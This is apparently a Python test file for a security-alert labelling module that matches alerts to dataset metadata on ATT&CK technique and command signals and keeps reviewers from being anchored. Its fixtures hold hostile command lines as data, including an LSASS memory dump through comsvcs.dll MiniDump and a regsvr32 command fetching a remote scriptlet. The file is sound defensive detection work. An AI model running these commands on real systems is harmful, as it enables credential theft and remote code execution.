"""Tests for corpus.labelling - the R1 proposal signals and the no-anchoring rule."""

from __future__ import annotations

from datetime import datetime, timezone

from corpus import labelling
from corpus.models import Label


def alert(tags=(), command="C:\\Windows\\System32\\rundll32.exe C:\\windows\\System32\\comsvcs.dll MiniDump 756",
          **event_fields) -> dict:
    event = {"Channel": "Microsoft-Windows-Sysmon/Operational", "EventID": "1",
             "CommandLine": command, "Image": "C:\\Windows\\System32\\rundll32.exe"}
    event.update(event_fields)
    return {
        "alert_id": "A-000000000001", "origin": "real",
        "rule": {"rule_id": "r1", "title": "Lsass Memory Dump via Comsvcs DLL", "level": "high",
                 "tags": list(tags)},
        "timestamp": "2020-10-18T19:50:09Z", "host": "WKST-01", "user": "SHIRE\\frodo",
        "event": event,
        "provenance": {"dataset": "SDWIN-201018195009", "source_file": "events.json", "record_index": 0},
    }


def metadata(technique="T1003", sub="001", adversary_view=None) -> dict:
    mapping = {"technique": technique}
    if sub:
        mapping["sub-technique"] = sub
    return {
        "id": "SDWIN-201018195009", "title": "Lsass Memory Dump via Comsvcs.dll",
        "attack_mappings": [mapping],
        "simulation": {"adversary_view": adversary_view if adversary_view is not None else
                       "C:\\Windows\\System32\\rundll32.exe C:\\windows\\System32\\comsvcs.dll, "
                       "MiniDump (Get-Process lsass).id $env:TEMP\\lsass-comsvcs.dmp full"},
    }


# ---- technique signal --------------------------------------------------------

def test_matching_sub_technique_is_a_match():
    matched, near = labelling.technique_signal(alert(tags=["attack.t1003.001"]), metadata())
    assert matched == ["T1003.001"] and near == []


def test_different_sub_techniques_sharing_a_parent_are_only_a_near_match():
    # Dataset documents DCSync (T1003.006); the rule detects LSASS dumping (T1003.001).
    # Both are credential access, but this is not evidence of the documented step.
    matched, near = labelling.technique_signal(alert(tags=["attack.t1003.001"]),
                                               metadata(technique="T1003", sub="006"))
    assert matched == [] and near == ["T1003"]


def test_parent_match_counts_when_one_side_names_no_sub_technique():
    matched, near = labelling.technique_signal(alert(tags=["attack.t1021"]),
                                               metadata(technique="T1021", sub=None))
    assert matched == ["T1021"] and near == []


def test_non_attack_tags_are_ignored():
    assert labelling.technique_signal(alert(tags=["attack.credential-access", "cve.2020-1472"]),
                                      metadata()) == ([], [])


# ---- command signal ----------------------------------------------------------

def test_command_signal_needs_both_a_binary_and_an_argument():
    binaries, arguments = labelling.command_signal(alert(), metadata())
    assert "comsvcs.dll" in binaries and "rundll32.exe" in binaries
    assert "minidump" in arguments


def test_command_signal_ignores_generic_words():
    # The documented command shares only "windows" and an executable with this alert.
    thin = labelling.command_signal(alert(command="C:\\Windows\\System32\\rundll32.exe"),
                                    metadata(adversary_view="rundll32.exe C:\\Windows\\whatever"))
    assert thin == ([], [])


def test_command_signal_reads_parent_fields_too():
    child = alert(command="powershell.exe -enc SQBGA",
                  ParentCommandLine="regsvr32.exe /s /i:http://10.10.10.5:8444/launcher.sct scrobj.dll")
    binaries, arguments = labelling.command_signal(
        child, metadata(adversary_view="regsvr32.exe /s /n /u /i:http://10.10.10.5:8444/launcher.sct scrobj.dll"))
    assert "regsvr32.exe" in binaries and arguments


# ---- proposals ---------------------------------------------------------------

def test_matched_alert_gets_a_usable_proposal():
    proposal = labelling.propose_one(alert(tags=["attack.t1003.001"]), metadata())
    assert proposal["status"] == "proposed"
    assert proposal["proposed_label"] == "malicious"
    assert proposal["proposed_label_source"] == "dataset_metadata"
    assert "R1" in proposal["proposed_rationale"]

    # The proposal must be directly usable as a Label once a reviewer signs it off.
    label = Label(alert_id=proposal["alert_id"], label=proposal["proposed_label"],
                  label_source=proposal["proposed_label_source"], rationale=proposal["proposed_rationale"],
                  attack_techniques=proposal["proposed_attack_techniques"], labelled_by="mansi",
                  labelled_at=datetime(2026, 9, 19, tzinfo=timezone.utc))
    assert label.label.value == "malicious"


def test_unmatched_alert_gets_no_proposed_label_so_the_reviewer_is_not_anchored():
    proposal = labelling.propose_one(alert(tags=[], command="whoami /groups"),
                                     metadata(technique="T1069", sub="001", adversary_view="net localgroup"))
    assert proposal["status"] == "needs_review"
    assert proposal["proposed_label"] is None
    assert proposal["proposed_rationale"] is None
    assert proposal["proposed_attack_techniques"] == []


def test_every_proposal_shows_the_reviewer_the_deciding_fields():
    proposal = labelling.propose_one(alert(ParentImage="C:\\Windows\\explorer.exe"), metadata())
    assert proposal["evidence_fields"]["CommandLine"].startswith("C:\\Windows\\System32\\rundll32.exe")
    assert proposal["evidence_fields"]["ParentImage"] == "C:\\Windows\\explorer.exe"
    assert proposal["host"] == "WKST-01" and proposal["rule_level"] == "high"

def test_an_alert_with_none_of_the_preferred_fields_still_shows_evidence():
    # PowerShell script-block alerts carry no CommandLine or Image at all. A reviewer must still
    # see something, otherwise the alert cannot be judged.
    script_alert = alert()
    script_alert["event"] = {"Channel": "Microsoft-Windows-PowerShell/Operational", "EventID": "4104",
                             "ScriptBlockText": "IF($PSVErsIoNTaBLe...GETFIe`Ld('cachedGroupPolicySettings')",
                             "ScriptBlockId": "15ca6879-8a8b-40db-b137-45f954f98ebf"}
    proposal = labelling.propose_one(script_alert, metadata())
    assert "ScriptBlockText" in proposal["evidence_fields"]
    assert proposal["evidence_fields"]


def test_evidence_falls_back_to_whatever_the_event_carries():
    odd = alert()
    odd["event"] = {"Channel": "Security", "EventID": "4688", "SomeOddField": "value here",
                    "AnotherField": "second value"}
    fields = labelling.evidence_fields(odd)
    assert fields == {"AnotherField": "second value", "SomeOddField": "value here"}
    assert "Channel" not in fields          # log-source housekeeping is not evidence


def test_documented_command_is_truncated_not_dumped_whole():
    long_view = "rundll32.exe minidump " + "x" * 5000
    proposal = labelling.propose_one(alert(), metadata(adversary_view=long_view))
    assert len(proposal["documented_command"]) == labelling.MAX_DOCUMENTED_COMMAND_CHARS